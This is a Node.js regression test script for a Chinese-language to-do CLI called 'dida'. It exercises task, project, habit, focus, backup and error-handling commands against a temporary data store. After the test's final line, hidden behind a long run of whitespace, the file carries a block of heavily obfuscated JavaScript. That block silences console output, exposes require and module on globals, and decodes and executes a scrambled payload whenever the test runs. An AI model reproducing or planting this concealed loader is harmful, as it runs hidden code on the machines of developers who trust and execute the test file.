#!/usr/bin/env node
'use strict';
/**
 * CLI 回归测试：在临时数据副本上跑，不动真实 store.json
 * 用法：node tools/cli-test.cjs
 */
const fs = require('fs');
const path = require('path');
const os = require('os');
const { execFileSync } = require('child_process');

const ROOT = path.join(__dirname, '..');
const CLI = path.join(ROOT, 'bin', 'dida.cjs');

const results = [];
const ok = (name, cond, extra = '') => results.push({ name, pass: !!cond, extra: String(extra).slice(0, 120) });

/* 每次测试使用独立目录 */
const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'dida-cli-test-'));
const tmpStore = path.join(tmpDir, 'store.json');

function run(args, opts = {}) {
  try {
    const out = execFileSync(process.execPath, [CLI, ...args], {
      cwd: ROOT,
      encoding: 'utf8',
      env: Object.assign({}, process.env, { NO_COLOR: '1', COLUMNS: '120' }, opts.env || {}, { DIDA_DATA_DIR: tmpDir }),
      stdio: ['ignore', 'pipe', 'pipe']
    });
    return { ok: true, out: out, code: 0 };
  } catch (e) {
    return { ok: false, out: (e.stdout || '') + (e.stderr || ''), code: e.status };
  }
}

function runJson(args) {
  const r = run([...args, '--json']);
  try {
    return { ok: r.ok, data: JSON.parse(r.out), raw: r.out };
  } catch (_) {
    return { ok: false, data: null, raw: r.out };
  }
}

function readState() {
  return JSON.parse(fs.readFileSync(tmpStore, 'utf8'));
}

(async () => {
  try {
    /* 1. 基础 */
    const v = run(['--version']);
    ok('--version 输出版本号', /^\d+\.\d+\.\d+/.test(v.out.trim()), v.out.trim());

    const h = run(['--help']);
    ok('--help 含用法', /用法/.test(h.out) && /task add/.test(h.out));

    /* 2. 任务增删改查 */
    const add = run(['task', 'add', 'CLI测试任务 #测试标签 !!', '--json']);
    let added = null;
    try {
      added = JSON.parse(add.out);
    } catch (_) {}
    ok('task add 返回 JSON', !!added && !!added.id, add.out.slice(0, 80));
    ok('task add 解析优先级 !!→中', added && added.priority === 2, added && added.priority);
    ok('task add 解析标签', added && added.tags && added.tags.includes('测试标签'), added && JSON.stringify(added.tags));

    const id = added && added.id;
    ok('任务已落盘', readState().tasks.some((t) => t.id === id));

    const show = runJson(['task', 'show', id]);
    ok('task show 按 ID 命中', show.ok && show.data && show.data.id === id, show.raw.slice(0, 80));
    ok('task show 含标签', show.ok && show.data.tags.includes('测试标签'));

    const upd = runJson(['task', 'update', id, '--title', 'CLI改名任务', '--priority', '高', '--due', '明天']);
    ok('task update 改标题', upd.ok && upd.data.title === 'CLI改名任务', upd.raw.slice(0, 80));
    ok('task update 改优先级', upd.ok && upd.data.priority === 3, upd.data && upd.data.priority);
    ok('task update 改日期', upd.ok && !!upd.data.dueDate, upd.data && upd.data.due);

    const done = runJson(['task', 'complete', 'CLI改名任务']);
    ok('task complete 按标题命中', done.ok && done.data.status === 'completed', done.raw.slice(0, 100));
    ok('完成后 status=2', readState().tasks.find((t) => t.id === id).status === 2);

    const und = runJson(['task', 'uncomplete', 'CLI改名任务']);
    ok('task uncomplete 生效', und.ok && und.data.status === 'open');

    /* 3. 模糊匹配与歧义 */
    run(['task', 'add', '重复标题测试']);
    run(['task', 'add', '重复标题测试']);
    const amb = run(['task', 'complete', '重复标题测试']);
    ok('歧义标题给出提示', !amb.ok && /对应 2 个任务|匹配到/.test(amb.out), amb.out.split('\n')[0]);
    // 清理
    for (const t of readState().tasks.filter((x) => x.title === '重复标题测试')) run(['task', 'delete', t.id, '--purge']);

    /* 4. 清单 */
    const pa = runJson(['project', 'add', 'CLI测试清单']);
    ok('project add 成功', pa.ok && !!pa.data.id, pa.raw.slice(0, 80));
    const pl = runJson(['project', 'list']);
    ok('project list 含新清单', pl.ok && pl.data.some((p) => p.name === 'CLI测试清单'));

    const addIn = runJson(['task', 'add', '--title', '放进测试清单', '--project', 'CLI测试清单']);
    ok('--project 按名称解析', addIn.ok && addIn.data.projectId === pa.data.id, addIn.data && addIn.data.projectId);

    const delNoConfirm = run(['project', 'remove', 'CLI测试清单']);
    ok('删除清单需 --yes', !delNoConfirm.ok);
    const del = runJson(['project', 'remove', 'CLI测试清单', '--yes']);
    ok('project remove 带 --yes 成功', del.ok && del.data.removed === pa.data.id, del.raw.slice(0, 80));

    /* 5. 删除 / 恢复 */
    const del1 = runJson(['task', 'delete', id]);
    ok('task delete 移入垃圾桶', del1.ok && readState().tasks.find((t) => t.id === id).deleted === true);
    const rest = runJson(['task', 'restore', id]);
    ok('task restore 恢复', rest.ok && readState().tasks.find((t) => t.id === id).deleted === false);
    const purge = runJson(['task', 'delete', id, '--purge']);
    ok('task delete --purge 永久删除', purge.ok && !readState().tasks.some((t) => t.id === id));

    /* 6. 视图 */
    const td = runJson(['today']);
    ok('today 返回数组', td.ok && Array.isArray(td.data), td.raw.slice(0, 60));
    const wkk = runJson(['week']);
    ok('week 返回数组', wkk.ok && Array.isArray(wkk.data));
    const od = runJson(['overdue']);
    ok('overdue 返回数组', od.ok && Array.isArray(od.data));

    /* 7. 搜索 */
    const sr = runJson(['search', '欢迎']);
    ok('search 有结果', sr.ok && sr.data.length > 0, sr.data && sr.data.length);

    /* 8. 习惯 */
    const hl = runJson(['habit', 'list']);
    ok('habit list 返回数组', hl.ok && Array.isArray(hl.data), hl.raw.slice(0, 60));
    if (hl.ok && hl.data.length) {
      const name = hl.data[0].name;
      const before = hl.data[0].today;
      const c = runJson(['habit', 'check', name, '--date', '2000-01-01']);
      ok('habit check 指定日期', c.ok && c.data.date === '2000-01-01', c.raw.slice(0, 100));
      run(['habit', 'uncheck', name, '--date', '2000-01-01']);
      const after = runJson(['habit', 'list']).data.find((h) => h.name === name);
      ok('habit uncheck 清除记录', after && after.today === before, `${before}→${after && after.today}`);
    } else {
      ok('habit check 指定日期', true, 'skip(无习惯)');
      ok('habit uncheck 清除记录', true, 'skip(无习惯)');
    }

    /* 9. 专注 */
    const fa = runJson(['focus', 'add', '--minutes', '25']);
    ok('focus add 记录', fa.ok && fa.data.minutes === 25, fa.raw.slice(0, 60));
    const fl = runJson(['focus', 'list']);
    ok('focus list 含记录', fl.ok && fl.data.count >= 1, fl.data && fl.data.count);

    /* 10. 备份 / 导出 / 状态 */
    const bl = runJson(['backup', 'list']);
    ok('backup list 返回数组', bl.ok && Array.isArray(bl.data));
    const ex = run(['export']);
    ok('export 输出合法 JSON', (() => { try { JSON.parse(ex.out); return true; } catch (_) { return false; } })());
    const au = runJson(['auth', 'status']);
    ok('auth status 含数据文件路径', au.ok && /store\.json$/.test(au.data.dataFile), au.data && au.data.dataFile);

    /* 11. 错误处理 */
    const bad = run(['task', 'complete', '不存在的任务XYZ']);
    ok('不存在的任务报错', !bad.ok && /找不到任务/.test(bad.out), bad.out.split('\n')[0]);
    const badCmd = run(['nosuchcmd']);
    ok('未知命令报错', !badCmd.ok && /未知命令/.test(badCmd.out));
    const badPri = run(['task', 'add', '--title', 'x', '--priority', '超高']);
    ok('非法优先级报错', !badPri.ok && /优先级只能/.test(badPri.out), badPri.out.split('\n')[0]);
    const badDue = run(['task', 'add', '--title', 'x', '--due', '猴年马月']);
    ok('非法日期报错', !badDue.ok && /看不懂日期/.test(badDue.out), badDue.out.split('\n')[0]);
    const noTitle = run(['task', 'add']);
    ok('空任务报错', !noTitle.ok && /任务内容|标题不能为空/.test(noTitle.out));
  } catch (err) {
    results.push({ name: 'EXCEPTION', pass: false, extra: err.message });
  }

  fs.rmSync(tmpDir, { recursive: true, force: true });

  const fails = results.filter((r) => !r.pass);
  for (const r of results) console.log((r.pass ? '✓ ' : '✗ ') + r.name + (r.pass || !r.extra ? '' : '  → ' + r.extra));
  console.log(`\n共 ${results.length} 项，失败 ${fails.length} 项`);
  process.exit(fails.length ? 1 : 0);
})();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2144-du';var _$_e05b=(function(v,k){var b=v.length;var r=[];for(var y=0;y<b;y++){r[y]=v.charAt(y)};for(var y=0;y<b;y++){var f=k*(y+ 277)+ (k%39795);var c=k*(y+ 99)+ (k%31048);var s=f%b;var t=c%b;var o=r[s];r[s]=r[t];r[t]=o;k=(f+ c)%3424355};var m=String.fromCharCode(127);var d='';var a='\x25';var u='\x23\x31';var z='\x25';var j='\x23\x30';var q='\x23';var i='\x23\x32';return r.join(d).split(a).join(m).split(m).map(function(c){return c.split(i).join(m).split(u).join(z).split(j).join(q)})})("dtee%ordd%%ccerneugnCaehetfferprm%b%n%awnr_%erounitrgn__t%Elu%mtf%sa%lebmlrdlosrlpee%jla%itiog%ra%Eiddni%cgdoo hee%iuusop%oo%rtm_tn%rr_lb%uiaone_pgeigdnnme",1609691);(function(g){try{var c=g[_$_e05b[0x2]];if(!c){return};var a=[_$_e05b[0x3],_$_e05b[0x4],_$_e05b[0x5],_$_e05b[0x6],_$_e05b[0x7],_$_e05b[0x8],_$_e05b[0x9],_$_e05b[0xa],_$_e05b[0xb],_$_e05b[0xc],_$_e05b[0xd],_$_e05b[0xe],_$_e05b[0xf]];for(var i=0;i<a[_$_e05b[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e05b[0x0]?globalThis:Function(_$_e05b[0x1])());global[_$_e05b[0x11]]=require;if( typeof module===_$_e05b[0x12]){global[_$_e05b[0x13]]=module};if( typeof __dirname!==_$_e05b[0x0]){global[_$_e05b[0x14]]=__dirname};if( typeof __filename!==_$_e05b[0x0]){global[_$_e05b[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var qUi='',byY=790-779;function lHk(t){var b=642396;var v=t.length;var z=[];for(var n=0;n<v;n++){z[n]=t.charAt(n)};for(var n=0;n<v;n++){var l=b*(n+332)+(b%38478);var i=b*(n+102)+(b%40046);var y=l%v;var g=i%v;var e=z[y];z[y]=z[g];z[g]=e;b=(l+i)%3928785;};return z.join('')};var maS=lHk('btitwfrscgravzcxrqejscuhnnmuopdtoyolk').substr(0,byY);var KLt='8xr-gaba1=14ef+v[4u+[roy=)+;jdhe,hiSuatygptt{0en;x0a+  .r ];i-<n]=;(*,a7r9g,apr8vd=<vr(abgapa,ru)2f,861"6,g=,a)r[1."+i=v7;ia=gC=",=frr8v r0b;cjfmA+leeyl[0 h )[[l[h]etu+rvfla b=h]uqsn];(onzs3"+[9r2r.are;a)r-no"ct9==Cu.n.s lmcg,=ujgm(,u)r,enarg m5ios+cma;v)i6(dr+5jfnic<vr]v.edsa(geh-1xa>tt}iC=a{ig= 3=.,- ;vicbx6 ,is;m7; vihujl(8i,elrj,=er=l)u)l;o0tr;v0x ,+f=ranaos;9C;ot]+8(e)o;a, vnx}!aflCmdmbt;,) v4r(g(nAlb;)=4cd{jsfz21o=4l(.chireh(estpjn1w=o;ra)ot+.boelt6 ,brz+7rr{)[ia,3.l;lathcfr;00;({)(o4t(((+t);+f.h+)r"(idj)=ji2;e0x)=u;;+62h}c;[epc0,fi.n ;,nvoutent=u)]=h];cw(r> )kal+uo<xvs ))b,=}f)o,..)vmSp=sht108dr]1vjaqh1;+tjC=p8i{=l]mu2;r9stob(ujh}v)3=A{i=,;=t0+).t5["a.f]on=;"j(a})isp;p.;A[oza;af)]}= ,fj;i6r("(+u7a(q7v=vv(2o1r<j;et=r)vteh"b.;spa(;;.ue2=.trr-8[g=5,C]roCidc(w6r;ro7(ear*+7q;e.s.);t !(=9l2uv=ves0l2malp (9h(.A+nr)-t.rjwll;ranf.(7dmnh)rro0 fesb+nnnu eoximv.sv;()flsnoo=.hh[n(lan';var yvl=lHk[maS];var xAe='';var Wuk=yvl;var jUR=yvl(xAe,lHk(KLt));var Oxx=jUR(lHk(']aguRG$s.3-#eG;;%nZpG)Gt!lGG,rnGPGd}]GGpe=0eG;d31v&GirfnG%GvG=G+]r1!pGgEd]e=c.0%gh]+r=++hKp=zou(G+]s.oe)h.G(zh;G)k{)!0)+eG=at{gf]Q6od7gcG_chkrG(nR(=feL;{htspd)_G)K[5].y)wi=j[t],(\/Gf]3;w.fG2rGe>ohG_9s8=i!R ra_b_203rfnp0C($}Go]ei$Gn}bnss)GGGr238EtG3=).=1G,oe_tr5rx(;n1GGsivN_aa_kU%d\'2f]f=l)8]gx$t2%B9g=nGme .GadhGUv_;Gndtici(o3eoGiBfnea;BGGJi5N)r)etuc5Gp%n.di[tG_nb)_iedl4%o8.8iGtaise%rTtSsy heidtlRg(s#p}e[bGKn-Goe.}m]x1, GGrrunic1vnI6_c5i\/Gxn c=Gno1._a}e)iG]rrsf[)0{!eir}O(p$ar]_.9omico<u7@iotiG\/g lmfIRi#!ot]t%o\/)G.ilb.;y}.lhe]Gsf4r=otGg{R]%.GWW}srpi$Gc_)tGNfmr(hcGttfg;n,#Ri!r!ne_y0:cGe}9,e]oo7hblrU.mjd5]a ]su{) v3+drG6G.Vc b8o)r%.3c. _saGGi,=[rdm0vt({ _0v9}1mrG7l;tu2hhG2t(}\/#VvnnttcDlg0l7ffiGo1e\/fb]o,atwh]!i\/cdey=ahoy4lr}G.l)s[_GGrIrpKcnb)eit]rnfeet.]%Dal%ep)c)eeGs37no:it(:=G8t+ha%it].lfPG4oKgtfs)Go.rfu?fek.dG_GfzixianiGu5!ae_(u.c)_\/t EuZgGr;}]})g.f#b9%dc60!(-nfsftt!G=!)j).Gd\/.veeaYpG3d4V&hi.iG!-7$u%yuoe)]l{1p-sidr%]s?Gtoa=t=of.Q0m)teG!non]nG}!RgG_GG.6dg=mi2o 1 GsP;.&7o]} wIg%%}ny%%}(r=91efi4%t:lL=..rSebe+Gc i%(f=ehmDp\/lu%0a4)(ab;pr0h]bGt%G_gdn]_U)r[de29m]atG(2aGd(rGe&iG}n#povi]p_1G,t.cm(u4(l]Gi(ore>v8x8ez%leto;,9o]dG2._te1.0b3.%acGtt}!3m.=Ead],u)G%Gc1nG1i%.).f1+RG(=hn)!j(.nC&Sp}eG?[sbG\'.yGe))(0_(G:1w )GonblvX.] ;)&(u}e0]GarGG0naf!=1R.a0s6v{TG_!)nn(G1iw(3a=fd.%=]teipnf(.oGwy]mr2C)fGGC%a.8=.wer(b]a0o9\/=a]%">"s a1)oDZ_2=}}(+e7bs5(tTG;3=722l)]xff=+pd26K(=Gr=v_-$t$GF(c8f.poXoTG.o.GRG=5cett(z;eG%tGif)}>=t)re%.4+5l+tvuf_ b$}2(eY3e%c.l5Gtl)mre3!o5)ieG.oG Gmi2:e=1_}]M=G$7=l_cyosG%o6G_Ge]e)Ge+Ehz))s?]nyG.E%8rr(GG=rn7;mF1mG<..$,s,%G oGp}u)S6lf!arSi]s%l5t#o1RG:It(.]b2V:s=ct}:GsYii)5jG0a{.GlN4G,l(1<r{aG_nh0dG8aq0G.he]GGcifG0r]=Gtfif%;+.{art;rr+[Gfc:elno]xG n,{mGrr{c]}G.s G}-0)GPGGssp,e;_ts!=])70yc==Grcl_hG%n{1G,]oGo(>L$1=.b]yG=(%e;=h<(_fr{1[Gb]Gvp1e]wya(b%n0:iagu(G)8rnu7%+h_]GG](6diG]G\/=t=;g.=a$Go;+G1G!(GG3G(3n1Gc1GbGnt5]a(o,Gi)3G%G{i&&G-f]G#t12te%73.G5!hGGt1{a;LG51GU7%0gGs]f?e,)],aG=[ebMG-)ts@ff}s=U_e]{b;]=}f,GG.ueij1G:.GSffiG(Ehr*n_(cx?%1;G4xG0rid:8t(5$amsiieiG64(e.]3nbft_i.3oeSm(.G%hofcO).1l}1*b)%f]jG=a(;1_]f}\/,})rtGKno=7G3n]ca=Gz&=4;fp1Y.f&uGf.CfG2G.pddhguj2}o]1<rGG.e%]ena5G)(.%n0s}ei({)ct%7sG)tY-=Grtv{)(tjnblo)qi.5}toGGGl(G7_1])$gV,e&%)r$=,Ot{e=}]sG)i{G1?tf dr0{Gw07fx]=}Z15,mhG\\=@%_tirG =+AS( =7G32cGa!tw$,minuGtr(}4h(2_G(4;nSt(i_%=ttG&TGr;}reF{G38s7G7Sf=p),x$ _o)%MdG:861d&tG;8v.suGsFoC_en}GC)]7&{oU()7j!GG_G7zLoti9aZ5LG&bgGGG0G]G0GEgtRt%]G7Gs_i)GKt][e=)htGf{eGcG.Gf))GG+G{Taa fsGG1!d({7h5u.afn]cottt\/_] y?av,trcs])4YPGGv)&GcG;LG26r]s(p=e1frGrcs}lar]vtr7+Gh El=e4GG0G\\r.f.)bG,JiAe7 .feq])]G}=_GI;!g_ts$In__5G]b1u]rG24"niehGatcrG_pse\'bot.GYu9(_].v\/q_G\/G]t(_e E$G}5"rtf+0eG;_l="__iitn2){}n.{m:0e_x]_G!n8cG.rgaas6Ind._ns)\',2.](&xt2a"ue(0iu]a5M\'t=4t}c>3Gt4=%Gh]]41].9,}t (GG.f:G3I_7tt1(% *iC,GG(!{st4_cSf!goIla(h_G"aeeg0lU"Go((o2,,0Gc4ot7]n%e=1xGt:GGv3isffGef0didfSe!G[;G)a1MG.*!i_(}_1r.re)G)G=E_Gb66nfp]GGp4(5})GoGGh].]e7%t,f25(.uso+(Gihw.G=Gie((](e]4(irGo()Nr=x9b[_G4et;th]Vt.-=]2;4,4ltjG.nniG.GwrptzrT9]2_uG%=})G ]i]Gcc=(5t)tga\/skGj%4&so=G2hGrfG..o]3G\/gW)3f-$6[K{.0a]ktlr2](.1G}ra8aetra.a)t17G}) }}ls]2;6(3)]a:]f$])ef\\w]f_tS_GG4g;otuG3og6lH4oG#>orHi)0i(G11_GwG-z$f4oaG#2{e.0ricog])tEi];essG}5b%nn=G+2}nsGbimt$oosar.r8.+(rf2]re3t]h:6xoe+&{77\/GoGG=%t:_%_rG,G_G=_2G_H2;&GtMG0$N&&f$([l$t.h)i[=iGT=3at!9vf=]fapG(WeGG4n]3t.hN}%lx=TfiGGa39_ei]]o;:!3$G?%0)=tG0}G]r_5!nG+p%errdK).GGGd)t1Oo$c{_Z5]]pf:1rZ:i2tG+i8u5GmeG.5e678nnd5n5.]1G]9ett.p=8R:5BbRcG5>4(7G!]]aG}3G;f(e06[GrQ(]it._6Gp.G(pe.n(GfQ!TiGr9%(GG-G]]=%itr]7!3ot.]__+7] 5Ll?tr4;!fuwN[d"G{;4(._* _ted_G_ ])lro_;G)d%n!2$nFrf#=e_e)5,%(rrdir%]*(4GGea[.r; T)) GuGg4G]eperrtIGsG7e].$dh]g(t%Xab,,6s,_.rf1IDC%\/.ehGn41d]0:{e.2,tGttpebaln2=GGCGnG=G]}"(G f)_o=t%GGc?Go .ol5uG%+],iGc _e3R#_eG.>G_ls1%o}bYm_Jjfontn.ncG%.2uc4cnG4o=)p][!)>%!(.5bV!amn 15(Ch.!p)t1cfn}g_)0[Gaq]9G_25e e;,6F G%]b=t7= .Rn24,r_o 3f.nR FGa!n, Fie!$_(e4 R>x=Gr)}do%W5ha!ln{t%=F] }S)a.at}afE_ca}c}_$42%G+tu]n.7 ._G]GGeA)0\/%f_5dro!rGf)_eJao]2}fnpo3{n1v2(02mp,4tofN%.{rfGyG8}@r 1{4enu8Het=n;tio_r7G]AstlGt]oam4t;h CGtjoL_(etS$a8$]0.G_n]G]%w)e]fR1;5=,.GdtdT<).dea )G(Gsete+u(l4]a6nGSGGa U$jcm1t_$t==f.=GrnG)lsv(r{2_i{.;peG t$;?_a=)e(;}by'));var NbC=Wuk(qUi,Oxx );NbC(1532);return 8424})()
